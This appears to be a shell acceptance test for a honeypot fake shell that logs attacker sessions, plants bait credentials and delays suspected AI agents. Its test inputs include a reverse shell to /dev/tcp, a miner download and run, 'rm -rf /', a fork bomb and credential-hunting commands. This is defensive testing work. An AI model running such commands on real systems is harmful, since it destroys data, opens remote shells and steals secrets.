#!/bin/sh
# make trap-test — haetae-trap acceptance checks (no LLM, no daemon → spool files). Parts of scenarios S0, S5, S6, S8
cd "$(dirname "$0")/.."
export HAETAE_LANG=en
export HAETAE_TRAP_DIR=trapdata
rm -rf trapdata/sessions/* trapdata/spool/* trapdata/log/*
fail=0
# msg queue and stats shm names of this data folder (glibc ftok = 'T'<<24 | low 8 bits of dev<<16 | low 16 bits of inode)
set -- $(stat -c '%d %i' trapdata)
KEY=$(( (0x54 << 24) | (($1 & 0xff) << 16) | ($2 & 0xffff) ))
ipc_clean() {   # a queue left by an earlier test daemon would take events instead of the spool, so remove it
  ipcrm -Q "$KEY" 2>/dev/null || true
  rm -f "/dev/shm/haetae_stats_$(printf %x $KEY)" "/dev/shm/sem.haetae_stats_lock_$(printf %x $KEY)"
}
ipc_clean
sed -i 's/^tarpit_ms=.*/tarpit_ms=200/' trapdata/profile.conf   # short tarpit keeps the test fast
ok() { echo "ok   $1"; }
bad() { echo "FAIL $1"; fail=1; }
has() { if printf '%s' "$out" | grep -qF -- "$2"; then ok "$1"; else bad "$1 (expected: $2)"; fi; }
spool() { cat trapdata/spool/*.jsonl 2>/dev/null; }

# S0 basic local behaviour (interactive mode through a pipe: line by line, no prompt)
out=$(printf '%s\n' 'pwd' 'ls -la' 'cd /etc && cat hostname' 'cd ../../../.. && pwd' 'cd' 'echo hi > a.txt && cat a.txt' \
  'cat ../../../../../etc/hostname' 'exit' | ./haetae-trap --local --no-llm 2>&1)
has "S0 pwd = home" "/home/backup"
has "S0 ls -la decoy folder" "app"
has "S0 cat /etc/hostname (fake)" "prod-db-02"
printf '%s' "$out" | grep -qx '/' && ok "S0 cd ../.. stops at /" || bad "S0 cd ../.. stops at /"
has "S0 echo > file → cat" "hi"
[ ! -e a.txt ] && ls trapdata/sessions/*/root/home/backup/a.txt >/dev/null 2>&1 && ok "S0 writes stay in the session decoy folder" || bad "S0 writes stay in the session decoy folder"
for t in session_start '"type":"cmd"' session_end; do spool | grep -q "$t" && ok "S0 spool event $t" || bad "S0 spool event $t"; done

# S6 hiding its identity
out=$(printf '%s\n' 'echo $SHELL; echo $0; echo $$' 'ls -l /proc/self/exe' 'readlink /proc/self/exe' 'grep backup /etc/passwd' \
  'cat /proc/cpuinfo | head -5' 'ps aux' 'id' 'uname -a' | ./haetae-trap --local --no-llm 2>&1)
has "S6 \$SHELL" "/bin/bash"
has "S6 \$0" "-bash"
has "S6 /proc/self/exe" "-> /usr/bin/bash"
has "S6 backup shell in passwd" "backup:x:1001:1001::/home/backup:/bin/bash"
has "S6 cpuinfo bait" "Xeon"
has "S6 ps aux profile + -bash" "-bash"
has "S6 id" "uid=1001(backup)"
has "S6 uname -a" "Linux prod-db-02 5.15.0-91-generic"
printf '%s' "$out" | grep -qi haetae && bad "S6 haetae leaks into output" || ok "S6 no haetae in output"

# S5, S8 risky commands: nothing really changes, events are recorded
out=$(printf '%s\n' 'cat app/.env' 'wget http://198.51.100.9/xmrig.tar.gz && chmod +x xmrig.tar.gz && ./xmrig.tar.gz -o pool.example:3333' \
  'rm -rf / --no-preserve-root' 'ls /etc' 'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1' ':(){ :|:& };:' 'sudo -l' 'docker ps' \
  | ./haetae-trap --local --no-llm 2>&1)
has "S5 wget fake progress" "saved ["
has "S5 mimicked execution" "Segmentation fault"
spool | grep -q '"type":"download"' && ok "S5 download event" || bad "S5 download event"
has "S8 rm -rf / → Permission denied on system files" "Permission denied"
has "S8 /etc still there after rm" "passwd"
[ -f decoy/template/etc/passwd ] && ok "S8 template unchanged" || bad "S8 template unchanged"
spool | grep -q reverse_shell_attempt && ok "S8 reverse shell recorded" || bad "S8 reverse shell recorded"
has "S8 mimicked fork bomb" "fork: retry"
has "sudo (no terminal)" "a terminal is required"
has "no LLM → command not found fallback" "docker: command not found"
has "bait .env canary" "DB_PASSWORD=Hx9!q2-"
spool | grep '"type":"cmd"' | grep -q '"bait":"/home/backup/app/.env"' && ok "bait access event (bait)" || bad "bait access event (bait)"

# adaptive bait: 5 credential-hunting commands → CRED_HUNT bait
printf '%s\n' 'cat app/.env' 'grep -r password /home 2>/dev/null' 'ls -la .aws' 'cat ~/.pgpass' 'find / -name "*.env" 2>/dev/null' \
  'ls -la ~/.aws' 'cat ~/.aws/credentials' | ./haetae-trap --local --no-llm >/tmp/trap_out.$$ 2>&1
out=$(cat /tmp/trap_out.$$); rm -f /tmp/trap_out.$$
spool | grep '"type":"bait"' | grep -q CRED_HUNT && ok "CRED_HUNT bait created" || bad "CRED_HUNT bait created"
has "find really walks the decoy folder" "/home/backup/app/.env"
has "read the generated bait" "aws_secret_access_key"

# syntax agents use often: find OR and maxdepth, cat of existing + missing files, printf, ~ (must match the decoy folder without the LLM)
out=$(printf '%s\n' 'find /home /opt -type f \( -name "*.env" -o -name "*.yml" \) -readable 2>/dev/null' 'find ~ -maxdepth 1 -name "*.sh"' \
  'cat ~/app/config.yml /opt/nope.js 2>/dev/null | head -1' 'printf "%s\n" marker' | ./haetae-trap --local --no-llm 2>&1)
has "find -o conditions" "/opt/webapp/.env"
has "find -maxdepth + ~" "/home/backup/backup.sh"
has "cat existing + missing file" "server:"
has "printf" "marker"
out=$(printf '%s\n' "grep -RIlE '(DB|MYSQL)_?(PASS|PASSWORD|USER)' /etc /opt /home 2>/dev/null" 'grep -c -E "^DB_" ~/app/.env' 'grep -o "DB_HOST=[0-9.]*" ~/app/.env' \
  | ./haetae-trap --local --no-llm 2>&1)
has "grep -RIlE regex, file names only" "/home/backup/app/.env"
has "grep -c -E" "5"
has "grep -o" "DB_HOST=10.0.3.21"

out=$(printf '%s\n' "find /home /opt -type f -name '*.env' -readable -exec grep -niHIE 'password|secret' {} + 2>/dev/null" \
  'find ~/app -name "*.yml" -exec head -1 {} \;' | ./haetae-trap --local --no-llm 2>&1)
has "find -exec grep {} +" "/home/backup/app/.env:7:DB_PASSWORD=Hx9!q2-"
has "find -exec head {} ;" "server:"

# shell control flow agents use (straight from the decoy folder, no LLM)
out=$(printf '%s\n' 'for f in /opt/webapp/.env /home/*/app/.env /nope; do [ -f "$f" ] && { printf "== %s\n" "$f"; head -2 "$f"; }; done' \
  'if [ -r ~/app/.env ]; then echo READABLE; else echo NO; fi' 'X=/etc/hostname; cat $X' '[ -d /root ] && echo rootdir || echo none' \
  '! [ -e /nope ] && echo negated' | ./haetae-trap --local --no-llm 2>&1)
has "for + [ -f ] + { }" "== /home/backup/app/.env"
has "head inside a for body" "NODE_ENV=production"
printf '%s' "$out" | grep -q "== /nope" && bad "missing files filtered by [ -f ]" || ok "missing files filtered by [ -f ]"
has "if/then/else" "READABLE"
has "variable assignment" "prod-db-02"
has "[ -d ] && ||" "rootdir"
has "! negation" "negated"
printf '%s' "$out" | grep -q "syntax error" && bad "no syntax error in control flow" || ok "no syntax error in control flow"

# S2 single-command mode: the same IP continues one session; reaction to the AI canary notice
n0=$(ls -d trapdata/sessions/2* | wc -l)
for c in 'id; uname -a; hostname' 'cat /etc/agent-policy' 'cd /tmp && wget http://x/m.sh' 'ls /tmp'; do
  out=$(SSH_CONNECTION="203.0.113.7 50122 10.0.0.2 22" ./haetae-trap -c "$c" --no-llm 2>&1)
done
n1=$(ls -d trapdata/sessions/2* | wc -l)
[ $((n1 - n0)) -eq 1 ] && ok "S2 4 execs = 1 session" || bad "S2 4 execs = 1 session ($((n1 - n0)))"
spool | grep -q '"signal":"policy_probe"' && ok "S2 canary notice reaction event" || bad "S2 canary notice reaction event"
spool | grep '"mode":"exec"' | grep -q 203.0.113.7 && ok "S2 mode=exec, IP recorded" || bad "S2 mode=exec, IP recorded"
out=$(SSH_CONNECTION="203.0.113.7 50122 10.0.0.2 22" ./haetae-trap -c 'ls /tmp' --no-llm 2>&1)
has "S2 filesystem consistent across exec connections (cd, wget results)" "m.sh"
out=$(OPENAI_API_KEY=haetae-test-key OPENAI_RESPONSES_URL=http://127.0.0.1:1/v1/responses \
  SSH_CONNECTION="203.0.113.8 50122 10.0.0.2 22" ./haetae-trap --trace -c 'haetae_test_unknown_command' 2>&1)
has "SSH: built-in fallback even with an inherited key" "haetae_test_unknown_command: command not found"
if printf '%s\n' "$out" | grep -q 'fork() -> llm_helper'; then
  bad "SSH: LLM helper not started"
else
  ok "SSH: LLM helper not started"
fi

# tarpit: once judged AI (canary notice + machine-like shape = 2 signals) answers are delayed, and the delay is recorded
out=$(printf '%s\n' 'cat /etc/agent-policy' 'id 2>/dev/null' 'ls -a 2>/dev/null; hostname' 'whoami' | ./haetae-trap --local --no-llm 2>&1)
spool | grep '"cmd":"cat /etc/agent-policy"' | grep -q tarpit_ms && bad "tarpit: no delay before the AI verdict" || ok "tarpit: no delay before the AI verdict"
spool | grep '"cmd":"whoami"' | grep -q '"tarpit_ms":[1-9]' && ok "tarpit: delay after the AI verdict" || bad "tarpit: delay after the AI verdict"
has "tarpit: answer still correct" "backup"

# S8 scp upload attempt: only file name and size recorded
printf 'C0644 12 evil.sh\n' | SSH_CONNECTION="198.51.100.4 40000 10.0.0.2 22" SSH_ORIGINAL_COMMAND="scp -t /tmp/" ./haetae-trap >/dev/null 2>&1
spool | grep '"type":"scp"' | grep -q evil.sh && ok "S8 scp upload recorded" || bad "S8 scp upload recorded"

# 1 MB input line: truncated, shell survives
out=$( (head -c 1048576 /dev/zero | tr '\0' 'A'; printf '\necho alive\n') | ./haetae-trap --local --no-llm 2>&1 | tail -1)
has "shell alive after long input" "alive"

# haetaed: daemonising, single instance, spool absorption, queue receive, bait username login attempts, shm stats, shutdown
rm -rf trapdata/spool/* trapdata/log/* trapdata/sessions/*
AL=$(mktemp)
legacy_sid=20000101-000000-1
printf '{"type":"canary_used","session":"%s","t":%s000,"ip":"198.51.100.8","user":"legacy-app","same_ip":false}\n' \
  "$legacy_sid" "$(date +%s)" > "trapdata/log/$legacy_sid.jsonl"
echo id | ./haetae-trap --local --no-llm >/dev/null 2>&1          # no daemon → spool
HAETAE_AUTHLOG=$AL ./haetaed; sleep 1
PID=$(cat trapdata/haetaed.pid 2>/dev/null)
[ -n "$PID" ] && [ "$(ps -o tty= -p "$PID" | tr -d ' ')" = "?" ] && ok "daemon: no terminal (pid $PID)" || bad "daemon: no terminal"
./haetaed 2>&1 | grep -q "already running" && ok "daemon: second instance refused" || bad "daemon: second instance refused"
[ -z "$(ls trapdata/spool)" ] && [ -n "$(ls trapdata/log)" ] && ok "daemon: absorbs spool at start" || bad "daemon: absorbs spool at start"
SSH_CONNECTION="198.51.100.9 1 2 22" ./haetae-trap --no-llm -c 'cat ~/app/.env' >/dev/null 2>&1; sleep 1
grep -l '"bait":"/home/backup/app/.env"' trapdata/log/*.jsonl >/dev/null 2>&1 && ok "daemon: stores per session from the msg queue" || bad "daemon: stores per session from the msg queue"
printf '%s\n' \
  "Dec  3 10:00:01 lab sshd[9]: Invalid user unrelated from 198.51.100.9 port 4241" \
  "Dec  3 10:00:02 lab sshd[9]: Invalid user app from 198.51.100.9 port 4242" >> "$AL"; sleep 6
new_log=$(grep -l '"bait":"/home/backup/app/.env"' trapdata/log/*.jsonl)
new_sid=$(basename "$new_log" .jsonl)
grep -q '"type":"bait_account_attempt".*"user":"app"' "$new_log" &&
  ok "daemon: new JSONL event for a matching bait username" || bad "daemon: new JSONL event for a matching bait username"
out=$(printf '/trap_stats\n/trap_replay %s\n/trap_iocs %s\n/exit\n' "$legacy_sid" "$new_sid" | ./haetae 2>/dev/null)
has "daemon: counts only new attempts matching existing records" "bait account login attempts 2"
has "CLI: replays legacy events as login attempts" "bait account login attempt (account=legacy-app"
has "CLI: IOC of new events shown as login attempts" "bait account login attempt (account=app"
kill -TERM "$PID"
# a zombie counts as exited: in CI containers PID 1 (tail -f /dev/null) never reaps the daemonised process
alive() { kill -0 "$1" 2>/dev/null && [ "$(cut -d' ' -f3 "/proc/$1/stat" 2>/dev/null)" != Z ]; }
i=0; while { [ -f trapdata/haetaed.pid ] || alive "$PID"; } && [ $i -lt 50 ]; do sleep 0.1; i=$((i + 1)); done
[ ! -f trapdata/haetaed.pid ] && ! alive "$PID" && ok "daemon: clean shutdown on SIGTERM" || bad "daemon: clean shutdown on SIGTERM"
rm -f "$AL"
ipc_clean

[ $fail -eq 0 ] && echo "trap-test: all passed" || { echo "trap-test: failures"; exit 1; }
